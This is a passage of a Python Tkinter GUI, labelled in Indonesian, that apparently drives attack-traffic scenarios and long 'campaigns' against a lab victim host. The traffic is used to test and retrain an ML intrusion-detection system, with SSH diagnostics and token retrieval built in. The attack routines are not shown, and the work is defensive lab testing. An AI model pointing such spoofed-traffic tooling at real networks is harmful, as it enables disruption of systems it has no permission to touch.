        ttk.Label(head, text="Log Serangan", style="Card.TLabel",
                  font=("Segoe UI", 10, "bold")).pack(side="left", padx=12, pady=6)
        ttk.Button(head, text="Bersihkan", command=self._clear_log).pack(side="right", padx=10)
        self.status_var = tk.StringVar(value="idle")
        ttk.Label(head, textvariable=self.status_var, style="Card.TLabel").pack(side="right")

        self.log = scrolledtext.ScrolledText(
            logwrap, bg=self.theme["log_bg"], fg=self.theme["log_fg"],
            insertbackground=self.theme["log_fg"],
            font=("Consolas", 9), relief="flat", wrap="word")
        self.log.pack(fill="both", expand=True, padx=8, pady=(0, 8))
        self._append("Siap. Pilih skenario, atur parameter, lalu JALANKAN.\n"
                     "Target default = victim 192.168.20.50. Jalankan sebagai Administrator.\n")
        self._finish_scrollable_panel(left)

    # ---- campaign tab ----
    def _build_campaign(self, parent):
        wrap = ttk.Frame(parent)
        wrap.pack(fill="both", expand=True, padx=6, pady=6)
        left_container, left = self._make_scrollable_panel(wrap, width=360)
        left_container.pack(side="left", fill="y", padx=(0, 10))

        def row(label, var, width=22):
            r = ttk.Frame(left, style="Card.TFrame")
            r.pack(fill="x", padx=12, pady=2)
            ttk.Label(r, text=label, style="Card.TLabel", width=24, anchor="w").pack(side="left")
            ttk.Entry(r, textvariable=var, width=width).pack(side="left")
            return r

        ttk.Label(left, text="Koneksi ke SAGEDRAL-ML (Linux)", style="Card.TLabel",
                  font=("Segoe UI", 11, "bold")).pack(anchor="w", padx=12, pady=(10, 4))
        self.camp_url = tk.StringVar(value="http://192.168.88.1:8000")
        self.camp_token = tk.StringVar(value=os.environ.get("SAGEDRAL_CAMPAIGN_TOKEN", ""))
        row("URL API:", self.camp_url, 28)
        row("Token kampanye:", self.camp_token, 28)
        tok_bar = ttk.Frame(left, style="Card.TFrame")
        tok_bar.pack(fill="x", padx=12, pady=(2, 0))
        ttk.Button(tok_bar, text="🔑 Ambil Token otomatis via SSH",
                   command=self._fetch_token_ssh).pack(side="left")
        ttk.Label(tok_bar, text=" (atau manual: sudo sagedral-ml campaign token)", style="Card.TLabel",
                  font=("Segoe UI", 8)).pack(side="left")

        ttk.Separator(left).pack(fill="x", padx=10, pady=8)
        ttk.Label(left, text="Durasi & pola", style="Card.TLabel",
                  font=("Segoe UI", 11, "bold")).pack(anchor="w", padx=12)
        r = ttk.Frame(left, style="Card.TFrame")
        r.pack(fill="x", padx=12, pady=2)
        ttk.Label(r, text="Durasi kampanye:", style="Card.TLabel", width=24, anchor="w").pack(side="left")
        self.camp_dur = tk.StringVar(value="1")
        ttk.Entry(r, textvariable=self.camp_dur, width=6).pack(side="left")
        self.camp_unit = tk.StringVar(value="hari")
        ttk.Combobox(r, textvariable=self.camp_unit, values=list(DURATION_UNITS), width=8,
                     state="readonly").pack(side="left", padx=4)
        self.camp_name = tk.StringVar(value="kampanye-lab")
        self.camp_idle = tk.StringVar(value="30")
        self.camp_normal = tk.StringVar(value="60")
        self.camp_cycles = tk.StringVar(value="3")
        self.camp_attack = tk.StringVar(value="90")
        row("Nama kampanye:", self.camp_name)
        row("Diam antar aktivitas (dtk):", self.camp_idle, 8)
        row("Aktivitas normal (dtk):", self.camp_normal, 8)
        row("Siklus normal per serangan:", self.camp_cycles, 8)
        row("Durasi tiap serangan (dtk):", self.camp_attack, 8)

        ttk.Separator(left).pack(fill="x", padx=10, pady=8)
        ttk.Label(left, text="Kelas serangan (NORMAL selalu ikut)", style="Card.TLabel",
                  font=("Segoe UI", 11, "bold")).pack(anchor="w", padx=12)
        grid = ttk.Frame(left, style="Card.TFrame")
        grid.pack(fill="x", padx=12, pady=4)
        self.camp_classes = {}
        for i, cls in enumerate(ATTACK_CLASSES):
            var = tk.BooleanVar(value=True)
            ttk.Checkbutton(grid, text=cls, variable=var, style="Card.TCheckbutton").grid(
                row=i // 2, column=i % 2, sticky="w", padx=4)
            self.camp_classes[cls] = var
        self.camp_scapy = tk.BooleanVar(value=_load_scapy() and _is_admin())
        ttk.Checkbutton(left, text="Pakai varian spoofed (scapy+Npcap, Administrator)",
                        variable=self.camp_scapy, style="Card.TCheckbutton").pack(
                        anchor="w", padx=12, pady=(4, 0))

        btns = ttk.Frame(left, style="Card.TFrame")
        btns.pack(fill="x", padx=12, pady=(10, 12))
        ttk.Button(btns, text="Tes koneksi", command=self._camp_test).pack(side="left")
        self.camp_start_btn = ttk.Button(btns, text="▶  MULAI KAMPANYE", style="Go.TButton",
                                         command=self._camp_start)
        self.camp_start_btn.pack(side="left", padx=8)
        self.camp_stop_btn = ttk.Button(btns, text="■ Stop", command=self._camp_stop_click, state="disabled")
        self.camp_stop_btn.pack(side="left")
        ttk.Button(left, text="⟳ Retrain sekarang (data kampanye + dataset)",
                   command=self._camp_retrain).pack(anchor="w", padx=12, pady=(0, 12))

        right = ttk.Frame(wrap)
        right.pack(side="left", fill="both", expand=True)
        stat = ttk.Frame(right, style="Card.TFrame")
        stat.pack(fill="x", pady=(0, 8))
        ttk.Label(stat, text="📊  Status kampanye (dari Linux)", style="Card.TLabel",
                  font=("Segoe UI", 10, "bold")).pack(anchor="w", padx=12, pady=(8, 2))
        self.camp_status = tk.Message(stat, width=600, text="belum terhubung", bg=self.theme["card"],
                                      fg=self.theme["msg_fg"], font=("Consolas", 9))
        self.camp_status.pack(anchor="w", padx=12, pady=(0, 10), fill="x")
        self.camp_log = scrolledtext.ScrolledText(
            right, bg=self.theme["log_bg"], fg=self.theme["log_fg"],
            insertbackground=self.theme["log_fg"],
            font=("Consolas", 9), relief="flat", wrap="word")
        self.camp_log.pack(fill="both", expand=True)
        self.camp_log.insert("end", "Kampanye = trafik NORMAL (diam -> request normal -> diam ...)\n"
                             "diselingi serangan tiap kelas. Linux merekam & melabeli flow otomatis,\n"
                             "lalu model di-retrain sendiri tiap 24 jam. IP attacker sebaiknya ada di\n"
                             "[ips].whitelist agar tidak terblokir selama kampanye.\n")
        self._finish_scrollable_panel(left)

    def _camp_api(self):
        return CampaignAPI(self.camp_url.get().strip(), self.camp_token.get().strip())

    def _camp_log(self, msg):
        self._camp_q.put(time.strftime("%H:%M:%S ") + msg + "\n")

    def _camp_test(self):
        def worker():
            try:
                st = self._camp_api().status()
                model = st.get("model") or {}
                self._camp_log(f"[OK] terhubung. Kampanye aktif: {st.get('active')} · model {model.get('version')} ({model.get('source')})")
            except Exception as exc:  # noqa: BLE001
                self._camp_log(f"[!] koneksi gagal: {exc}")
        threading.Thread(target=worker, daemon=True).start()

    def _camp_start(self):
        if self._camp_runner and self._camp_runner.is_alive():
            return
        try:
            duration = float(self.camp_dur.get()) * DURATION_UNITS[self.camp_unit.get()]
            idle, normal = float(self.camp_idle.get()), float(self.camp_normal.get())
            cycles, attack = int(self.camp_cycles.get()), float(self.camp_attack.get())
            ipaddress.ip_address(self.target_var.get().strip())
        except (ValueError, KeyError) as exc:
            messagebox.showerror("Input salah", str(exc))
            return
        if not self.camp_token.get().strip():
            messagebox.showerror("Token kosong", "Isi token kampanye (sudo sagedral-ml campaign token di Linux).")
            return
        classes = [c for c, v in self.camp_classes.items() if v.get()]
        use_scapy = bool(self.camp_scapy.get())
        if use_scapy and not (_load_scapy() and _is_admin()):
            if not messagebox.askyesno("scapy/Administrator", "Varian spoofed butuh scapy+Npcap dan Administrator.\n"
                                       "Lanjut dengan varian socket biasa saja?"):
                return
            use_scapy = False
        attach = False
        try:
            st = self._camp_api().status()
        except Exception as exc:  # noqa: BLE001
            messagebox.showerror("Linux tidak terjangkau", str(exc))
            return
        if st.get("active"):
            camp = st.get("campaign") or {}
            rem = float(camp.get("remaining_seconds") or 0)
            ans = messagebox.askyesnocancel(
                "Kampanye sudah berjalan",
                f"Di Linux sudah ada kampanye aktif '{camp.get('name')}' (sisa {rem / 3600:.1f} jam),\n"
                "kemungkinan sisa dari percobaan sebelumnya.\n\n"
                "YA     = lanjutkan kampanye itu dari GUI ini\n"
                "TIDAK  = hentikan kampanye itu lalu mulai kampanye baru\n"
                "BATAL  = jangan lakukan apa-apa")
            if ans is None:
                return
            if ans:
                attach = True
            else:
                try:
                    self._camp_api().stop()
                    self._camp_log("[KAMPANYE] kampanye lama dihentikan.")
                except Exception as exc:  # noqa: BLE001
                    messagebox.showerror("Gagal menghentikan", str(exc))
                    return
        self._camp_stop.clear()
        self._camp_runner = CampaignRunner(
            self._camp_api(), self.target_var.get().strip(), duration, classes, idle, normal, cycles,
            attack, use_scapy, self._camp_log, self._camp_stop, name=self.camp_name.get().strip(),
            attach=attach)
        self._camp_runner.start()
        self.camp_start_btn.config(state="disabled")
        self.camp_stop_btn.config(state="normal")
        self._camp_log(f"[KAMPANYE] mulai {self.camp_dur.get()} {self.camp_unit.get()} · kelas: NORMAL + {', '.join(classes) or '-'}")

    def _camp_retrain(self):
        def worker():
            try:
                self._camp_api().retrain()
                self._camp_log("[RETRAIN] dimulai di Linux (bisa beberapa menit). Hasil tampil di 'Retrain akhir'.")
            except Exception as exc:  # noqa: BLE001
                self._camp_log(f"[!] Retrain ditolak: {exc}")
        threading.Thread(target=worker, daemon=True).start()

    def _camp_stop_click(self):
        runner = self._camp_runner
        if runner is not None and runner.is_alive():
            self._camp_stop.set()
            self._camp_log("[KAMPANYE] menghentikan (slot berjalan dihentikan, jendela ditutup)...")
            return
        # Tidak ada penjadwal di GUI ini: kampanye di Linux "yatim" -> hentikan langsung.
        def worker():
            try:
                self._camp_api().stop()
                self._camp_log("[KAMPANYE] kampanye di Linux dihentikan.")
            except Exception as exc:  # noqa: BLE001
                self._camp_log(f"[!] Gagal menghentikan kampanye: {exc}")
        threading.Thread(target=worker, daemon=True).start()

    def _camp_poll_status(self):
        runner = self._camp_runner
        local_running = runner is not None and runner.is_alive()
        if not local_running:
            self.camp_start_btn.config(state="normal")
            # Stop aktif juga bila Linux masih punya kampanye aktif (mis. sisa
            # percobaan yang jawabannya timeout) — lihat _camp_server_active.
            self.camp_stop_btn.config(state="normal" if self._camp_server_active else "disabled")
        try:
            while True:
                self.camp_log.insert("end", self._camp_q.get_nowait())
                self.camp_log.see("end")
        except queue.Empty:
            pass
        if self.camp_token.get().strip():
            def worker(phase=(runner.phase if runner and runner.is_alive() else "-")):
                try:
                    st = self._camp_api().status()
                except Exception as exc:  # noqa: BLE001
                    text = f"Linux tidak terjangkau: {exc}"
                else:
                    self._camp_server_active = bool(st.get("active"))
                    if self._camp_server_active and phase == "-":
                        phase = "TIDAK ADA penjadwal di GUI ini (kampanye yatim) — klik Stop atau MULAI untuk melanjutkan"
                    camp = st.get("campaign") or {}
                    counts = camp.get("counts") or {}
                    rem = float(camp.get("remaining_seconds") or 0)
                    drift = st.get("drift") or {}
                    model = st.get("model") or {}
                    retrain = st.get("retrain") or {}
                    last = retrain.get("last_result") or {}
                    lines = [
                        f"Fase GUI      : {phase}",
                        f"Kampanye      : {'AKTIF' if st.get('active') else 'tidak aktif'} {camp.get('name', '')}"
                        f"  sisa {int(rem // 86400)}h {int(rem % 86400 // 3600)}j {int(rem % 3600 // 60)}m",
                        "Flow terlabel : " + "  ".join(f"{k}={v}" for k, v in counts.items()),
                        f"Dilewati      : {camp.get('skipped', {})}",
                        f"Model         : {model.get('version')} ({model.get('source')})",
                        f"Drift PSI     : {drift.get('psi', 0):.3f} (ambang {drift.get('threshold', 0.25)})",
                        f"Retrain akhir : {describe_retrain(last)}",
                    ]
                    text = "\n".join(lines)
                self.after(0, lambda: self.camp_status.config(text=text))
            threading.Thread(target=worker, daemon=True).start()
        self.after(10000, self._camp_poll_status)

    # ---- scenario selection ----
    def _select_scenario(self, key):
        self._current = key
        self.scn_var.set(key)
        self.expect_lbl.config(text=SCENARIOS[key]["expect"])
        for w in self.param_frame.winfo_children():
            w.destroy()
        self._param_vars = {}
        for pkey, (label, default) in SCENARIOS[key]["params"].items():
            row = ttk.Frame(self.param_frame, style="Card.TFrame")
            row.pack(fill="x", pady=2)
            ttk.Label(row, text=label + ":", style="Card.TLabel",
                      width=28, anchor="w").pack(side="left")
            var = tk.StringVar(value=default)
            ttk.Entry(row, textvariable=var, width=16).pack(side="left")
            self._param_vars[pkey] = var
        # Rebind the wheel only on the freshly (re)created param rows —
        # rebinding the whole scrollable panel here would stack duplicate
        # handlers on unchanged widgets every time the scenario changes.
        canvas = getattr(self.param_frame.master, "_wheel_canvas", None)
        if canvas is not None:
            self._bind_wheel_recursive(self.param_frame, canvas)

    # ---- preflight / checks ----
    def _refresh_preflight(self):
        admin = "ADMIN ✔" if _is_admin() else "BUKAN admin ✖ (raw socket gagal)"
        scapy = "scapy ✔" if _load_scapy() else "scapy/Npcap ✖"
        self.preflight_lbl.config(text=f"{admin}   ·   {scapy}")

    def _check_scapy(self):
        if _load_scapy():
            messagebox.showinfo("scapy", "scapy + backend siap untuk skenario spoofed.")
        else:
            messagebox.showwarning(
                "scapy belum siap",
                "Skenario spoofed (S2..S5b) butuh scapy + Npcap.\n\n"
                "  pip install scapy\n  Npcap: https://npcap.com/ (mode WinPcap compatible)\n\n"
                f"Detail: {_SCAPY['err']}")
        self._refresh_preflight()

    def _ping_target(self):
        tgt = self.target_var.get().strip()
        self._append(f"\n$ ping {tgt}\n")

        def worker():
            import subprocess
            cmd = (["ping", "-n", "3", tgt] if os.name == "nt"
                   else ["ping", "-c", "3", tgt])
            try:
                out = subprocess.run(cmd, capture_output=True, text=True, timeout=12)
                self._log_q.put(out.stdout + (out.stderr or ""))
            except Exception as exc:
                self._log_q.put(f"[!] ping gagal: {exc}\n")
        threading.Thread(target=worker, daemon=True).start()

    # ---- run / stop ----
    def _start(self):
        if self._worker and self._worker.is_alive():
            return
        key = self._current
        target = self.target_var.get().strip()
        try:
            ipaddress.ip_address(target)
        except ValueError:
            messagebox.showerror("Target salah", f"'{target}' bukan IP valid.")
            return
        if SCENARIOS[key]["needs_scapy"] and not _load_scapy():
            messagebox.showerror("scapy perlu",
                                 "Skenario ini butuh scapy + Npcap. Lihat 'Cek Npcap/scapy'.")
            return
        if SCENARIOS[key]["needs_scapy"] and not _is_admin():
            if not messagebox.askyesno(
                    "Bukan Administrator",
                    "Raw socket biasanya butuh hak Administrator. Tetap lanjut?"):
                return
        params = {k: v.get().strip() for k, v in self._param_vars.items()}
        self._stop_event.clear()
        ctx = RunCtx(target, params, lambda m: self._log_q.put(m + "\n"), self._stop_event)
        runner = RUNNERS[key]

        def worker():
            self._set_running(True, key)
            before_snap = None
            ssh_target = self.ssh_var.get().strip()
            if self.auto_ssh_var.get() and ssh_target:
                try:
                    before_snap = ssh_diag.probe_linux(ssh_target, mode="snapshot", limit=1, victim_ip=target)
                    self._log_q.put(
                        f"[SSH] Baseline sensor terekam (pkts={before_snap.get('live', {}).get('packets_captured_total', 0)}, "
                        f"flows={before_snap.get('live', {}).get('flows_processed_total', 0)}, "
                        f"max_alert=#{before_snap.get('max_alert_id', 0)})\n"
                    )
                except Exception as exc:
                    self._log_q.put(f"[SSH] Lewati baseline SSH ({str(exc).splitlines()[0]})\n")
            self._last_scn_run = {"key": key, "target": target, "params": dict(params), "before": before_snap}
            start = time.time()
            try:
                runner(ctx)
            except StopSignal:
                self._log_q.put("\n[!] DIHENTIKAN oleh user.\n")
            except Exception as exc:
                self._log_q.put(f"\n[FATAL] {type(exc).__name__}: {exc}\n")
            finally:
                elapsed = time.time() - start
                self._log_q.put(f"[i] Selesai pengiriman dalam {elapsed:.1f}s.\n")
                if self.auto_ssh_var.get() and ssh_target:
                    self._log_q.put("[SSH] Menunggu 3.5 detik agar pipeline/DB Linux selesai memproses flow...\n")
                    time.sleep(3.5)
                    try:
                        since_id = int((before_snap or {}).get("max_alert_id") or 0)
                        after_snap = ssh_diag.probe_linux(
                            ssh_target, mode="snapshot", since_id=since_id, limit=50, victim_ip=target
                        )
                        report = ssh_diag.diagnose_scenario(key, target, params, before_snap, after_snap)
                        self._log_q.put(report + "\n")
                    except Exception as exc:
                        self._log_q.put(f"[SSH] Konfirmasi otomatis belum berhasil: {exc}\n")
                else:
                    self._log_q.put("Verifikasi manual: dashboard Alerts / klik '🔍 Cek SSH'\n")
                self._set_running(False, key)
        self._worker = threading.Thread(target=worker, daemon=True)
        self._worker.start()

    def _stop(self):
        self._stop_event.set()
        self.status_var.set("menghentikan…")

    def _set_running(self, running, key):
        def apply():
            self.run_btn.config(state="disabled" if running else "normal")
            self.stop_btn.config(state="normal" if running else "disabled")
            self.status_var.set(f"BERJALAN · {key}" if running else "idle")
        self.after(0, apply)

    # ---- log plumbing ----
    def _append(self, text):
        self.log.insert("end", text)
        self.log.see("end")

    def _clear_log(self):
        self.log.delete("1.0", "end")

    def _poll_log(self):
        try:
            while True:
                self._append(self._log_q.get_nowait())
        except queue.Empty:
            pass
        try:
            while True:
                self.diag_log.insert("end", self._diag_q.get_nowait())
                self.diag_log.see("end")
        except queue.Empty:
            pass
        self.after(80, self._poll_log)

    # ---- SSH diagnostics & live confirmation ----
    def _build_diag(self, parent):
        wrap = ttk.Frame(parent)
        wrap.pack(fill="both", expand=True, padx=6, pady=6)
        left_container, left = self._make_scrollable_panel(wrap, width=340)
        left_container.pack(side="left", fill="y", padx=(0, 10))

        ttk.Label(left, text="Diagnostik SSH -> Linux", style="Card.TLabel",
                  font=("Segoe UI", 11, "bold")).pack(anchor="w", padx=12, pady=(10, 4))
        ssh_bar = ttk.Frame(left, style="Card.TFrame")
        ssh_bar.pack(fill="x", padx=12, pady=(0, 2))
        ttk.Label(ssh_bar, text="SSH Linux:", style="Card.TLabel").pack(side="left")
        ttk.Entry(ssh_bar, textvariable=self.ssh_var, width=20).pack(side="left", padx=(6, 6))
        ttk.Button(ssh_bar, text="Tes SSH", command=self._test_ssh_btn).pack(side="left")

        # Login via PASSWORD -> laptop mana pun bisa jadi attacker tanpa SSH key.
        pass_bar = ttk.Frame(left, style="Card.TFrame")
        pass_bar.pack(fill="x", padx=12, pady=(0, 2))
        ttk.Label(pass_bar, text="Password:", style="Card.TLabel").pack(side="left")
        self._ssh_pass_entry = ttk.Entry(
            pass_bar, textvariable=self.ssh_pass_var, width=18, show="•")
        self._ssh_pass_entry.pack(side="left", padx=(6, 6))
        self._show_pass_var = tk.BooleanVar(value=False)
        ttk.Checkbutton(
            pass_bar, text="lihat", variable=self._show_pass_var,
            style="Card.TCheckbutton",
            command=lambda: self._ssh_pass_entry.configure(
                show="" if self._show_pass_var.get() else "•"),
        ).pack(side="left")

        sudo_bar = ttk.Frame(left, style="Card.TFrame")
        sudo_bar.pack(fill="x", padx=12, pady=(0, 6))
        ttk.Label(sudo_bar, text="Password sudo:", style="Card.TLabel").pack(side="left")
        ttk.Entry(sudo_bar, textvariable=self.sudo_pass_var, width=14, show="•").pack(
            side="left", padx=(6, 6))
        ttk.Label(sudo_bar, text="(kosong jika NOPASSWD)", style="Card.TLabel",
                  font=("Segoe UI", 7)).pack(side="left")

        diag_intro = tk.Message(
            left, width=290, bg=self.theme["card"], fg=self.theme["msg_fg"], font=("Segoe UI", 8),
            text="Login cukup pakai PASSWORD Linux (tanpa daftar SSH key) — isi field di atas,\n"
                 "lalu klik 'Tes SSH'. Kosongkan password kalau laptop ini sudah punya SSH key.\n\n"
                 "Sekali di laptop Linux: git pull && bash scripts/start_lab.sh (whitelist + sudo "
                 "diagnostik). Tombol di bawah membaca DB, model, PSI drift, dan log lewat SSH."
        )
        diag_intro.pack(anchor="w", padx=12, pady=(0, 8))
        self._raw_messages.append(diag_intro)

        actions = [
            ("🩺  Cek Kesehatan Full-Stack", self._diag_health),
            ("📊  Audit Model & Data Training", self._diag_model),
            ("🚨  20 Alert Terakhir (ML vs Rule)", self._diag_alerts),
            ("🔓  Unblock Lab & Ambil Token", self._diag_unblock_and_token),
            ("🔄  Git Pull + Sync & Restart Linux", self._diag_sync_linux),
        ]
        for label, fn in actions:
            ttk.Button(left, text=label, command=fn, width=32).pack(fill="x", padx=12, pady=3)

        ttk.Separator(left).pack(fill="x", padx=10, pady=8)
        ttk.Label(left, text="Perintah SSH kustom (opsional):", style="Card.TLabel",
                  font=("Segoe UI", 9, "bold")).pack(anchor="w", padx=12)
        self.custom_ssh_cmd = tk.StringVar(value="sudo journalctl -u sagedral-ml -n 30 --no-pager")
        ttk.Entry(left, textvariable=self.custom_ssh_cmd, width=34).pack(fill="x", padx=12, pady=4)
        ttk.Button(left, text="▶ Jalankan Perintah SSH", command=self._diag_custom_cmd).pack(
            fill="x", padx=12, pady=(0, 10)
        )

        right = ttk.Frame(wrap, style="Card.TFrame")
        right.pack(side="left", fill="both", expand=True)
        head = ttk.Frame(right, style="Card.TFrame")
        head.pack(fill="x")
        ttk.Label(head, text="Output Diagnostik Live (Linux via SSH)", style="Card.TLabel",
                  font=("Segoe UI", 10, "bold")).pack(side="left", padx=12, pady=6)
        ttk.Button(head, text="Bersihkan",
                   command=lambda: self.diag_log.delete("1.0", "end")).pack(side="right", padx=10)
        self.diag_log = scrolledtext.ScrolledText(
            right, bg=self.theme["log_bg"], fg=self.theme["log_fg"],
            insertbackground=self.theme["log_fg"],
            font=("Consolas", 9), relief="flat", wrap="word"
        )
        self.diag_log.pack(fill="both", expand=True, padx=8, pady=(0, 8))
        self.diag_log.insert(
            "end",
            "Siap mendiagnosis laptop Linux lewat SSH.\n"
            "Jika baru pertama kali: di laptop Linux jalankan `git pull && bash scripts/start_lab.sh`,\n"
            "lalu klik 'Tes SSH' di atas atau salah satu tombol di kiri.\n"
        )
        self._finish_scrollable_panel(left)

    def _dlog(self, text: str):
        self._diag_q.put(f"\n[{time.strftime('%H:%M:%S')}]\n{text}\n")

    def _auto_init_ssh_token(self):
        if self.camp_token.get().strip():
            return

        def worker():
            try:
                tok = ssh_diag.fetch_campaign_token(self.ssh_var.get().strip())
                if tok:
                    self.after(0, lambda: self.camp_token.set(tok))
                    self._camp_log("[SSH] Token kampanye berhasil diambil otomatis dari Linux.")
            except Exception:
                pass
        threading.Thread(target=worker, daemon=True).start()

    def _fetch_token_ssh(self):
        def worker():
            try:
                tok = ssh_diag.fetch_campaign_token(self.ssh_var.get().strip())
                self.after(0, lambda: self.camp_token.set(tok))
                self._camp_log(f"[SSH] Token kampanye aktif diambil: {tok[:8]}...")
            except Exception as exc:
                self._camp_log(f"[!] Gagal ambil token via SSH: {exc}")
        threading.Thread(target=worker, daemon=True).start()

    def _test_ssh_btn(self):
        ssh_target = self.ssh_var.get().strip()

        def worker():
            rc, out, err = ssh_diag.ssh_exec(
                ssh_target, "hostname && whoami && sudo -n true && echo SUDO_OK"
            )
            if rc == 0:
                try:
                    tok = ssh_diag.fetch_campaign_token(ssh_target)
                    if tok and not self.camp_token.get().strip():
                        self.after(0, lambda: self.camp_token.set(tok))
                except Exception:
                    pass
                msg = f"SSH & passwordless sudo TERHUBUNG ke {ssh_target}!\n\n{out.strip()}"
                self.after(0, lambda: messagebox.showinfo("SSH Siap", msg))
            else:
                msg = (
                    f"Belum bisa SSH tanpa password ke {ssh_target} (rc={rc}):\n{(err or out).strip()}\n\n"
                    "Di laptop Linux cukup jalankan sekali:\n"
                    "  git pull\n"
                    "  bash scripts/start_lab.sh"
                )
                self.after(0, lambda: messagebox.showwarning("SSH Belum Siap", msg))
        threading.Thread(target=worker, daemon=True).start()

    def _reverify_last(self):
        ssh_target = self.ssh_var.get().strip()
        last = self._last_scn_run or {
            "key": self._current,
            "target": self.target_var.get().strip(),
            "params": {k: v.get().strip() for k, v in self._param_vars.items()},
            "before": None,
        }
        self._log_q.put(f"\n[SSH] Mengecek ulang hasil {last['key']} di Linux ({ssh_target})...\n")

        def worker():
            try:
                since_id = int((last.get("before") or {}).get("max_alert_id") or 0)
                after = ssh_diag.probe_linux(
                    ssh_target, mode="snapshot", since_id=since_id, limit=50, victim_ip=last["target"]
                )
                self._log_q.put(
                    ssh_diag.diagnose_scenario(
                        last["key"], last["target"], last["params"], last.get("before"), after
                    ) + "\n"
                )
            except Exception as exc:
                self._log_q.put(f"[SSH] Gagal cek ulang: {exc}\n")
        threading.Thread(target=worker, daemon=True).start()

    def _diag_health(self):
        ssh_target = self.ssh_var.get().strip()
        threading.Thread(
            target=lambda: self._run_diag_fn(
                lambda: ssh_diag.format_health_report(ssh_diag.probe_linux(ssh_target, mode="health"))
            ),
            daemon=True,
        ).start()

    def _diag_model(self):
        ssh_target = self.ssh_var.get().strip()
        threading.Thread(
            target=lambda: self._run_diag_fn(
                lambda: ssh_diag.format_model_audit(ssh_diag.probe_linux(ssh_target, mode="snapshot"))
            ),
            daemon=True,
        ).start()

    def _diag_alerts(self):
        ssh_target = self.ssh_var.get().strip()
        threading.Thread(
            target=lambda: self._run_diag_fn(
                lambda: ssh_diag.format_recent_alerts(ssh_diag.probe_linux(ssh_target, mode="snapshot", limit=20))
            ),
            daemon=True,
        ).start()

    def _diag_unblock_and_token(self):
        ssh_target = self.ssh_var.get().strip()

        def job():
            ub = ssh_diag.unblock_lab_hosts(ssh_target, victim_ip=self.target_var.get().strip())
            tok = ssh_diag.fetch_campaign_token(ssh_target)
            self.after(0, lambda: self.camp_token.set(tok))
            return f"Host lab di-unblock & Token Kampanye disalin ke tab Kampanye!\nToken: {tok}\n\n{ub}"
        threading.Thread(target=lambda: self._run_diag_fn(job), daemon=True).start()

    def _diag_sync_linux(self):
        ssh_target = self.ssh_var.get().strip()
        self._dlog(f"Menjalankan git pull + update.sh di {ssh_target} (tunggu ~10-30 detik)...")
        threading.Thread(
            target=lambda: self._run_diag_fn(lambda: ssh_diag.sync_and_restart_linux(ssh_target)),
            daemon=True,
        ).start()

    def _diag_custom_cmd(self):
        ssh_target = self.ssh_var.get().strip()
        cmd = self.custom_ssh_cmd.get().strip()
        if not cmd:
            return

        def job():
            rc, out, err = ssh_diag.ssh_exec(ssh_target, cmd, timeout=30.0)
            return f"$ ssh {ssh_target} \"{cmd}\"  (rc={rc})\n{out}{err}".strip()
        threading.Thread(target=lambda: self._run_diag_fn(job), daemon=True).start()

    def _run_diag_fn(self, fn):
        try:
            self._dlog(fn())
        except Exception as exc:
            self._dlog(f"[ERROR] {exc}")


def main():
    if sys.platform == "win32":
        try:
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass
    app = AttackerGUI()
    app.mainloop()


if __name__ == "__main__":
    main()
